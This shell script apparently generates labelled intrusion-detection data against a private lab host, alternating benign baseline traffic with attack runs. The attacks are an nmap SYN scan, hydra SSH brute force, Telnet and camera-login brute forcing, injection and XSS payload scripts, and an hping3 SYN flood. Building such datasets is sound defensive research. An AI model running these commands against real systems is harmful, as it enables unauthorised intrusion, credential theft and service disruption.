cd ~/attacks
export SESSION=S2
sudo -v
( while true; do sudo -n true; sleep 50; done ) & KEEP=$!
./logrun.zsh normal_baseline mixed "benign web MQTT ping traffic" ./normal_traffic.zsh 5 ; sleep 90
./logrun.zsh scanning nmap "SYN scan ports 1-10000" sudo nmap -sS -T4 -p 1-10000 192.168.50.20 ; sleep 90
./logrun.zsh password hydra "SSH brute force port 2222" hydra -I -L userlist.txt -P passlist.txt -s 2222 -t 4 ssh://192.168.50.20 ; sleep 90
./logrun.zsh password nc "Telnet brute force port 2223" ./telnet_brute.zsh ; sleep 90
./logrun.zsh password curl "HTTP login brute force camera" ./pass_camera_page.zsh ; sleep 90
./logrun.zsh injection curl "SQLi and command injection payloads" ./sql_injection_script.zsh injection_payloads.txt ; sleep 90
./logrun.zsh xss curl "XSS payloads" ./sql_injection_script.zsh xss_payloads.txt ; sleep 90
./logrun.zsh dos hping3 "SYN flood port 80 2000 packets" sudo timeout 60 hping3 -S -p 80 -i u10000 -c 2000 192.168.50.20 ; sleep 90
./logrun.zsh normal_baseline mixed "benign web MQTT ping traffic" ./normal_traffic.zsh 5
kill $KEEP
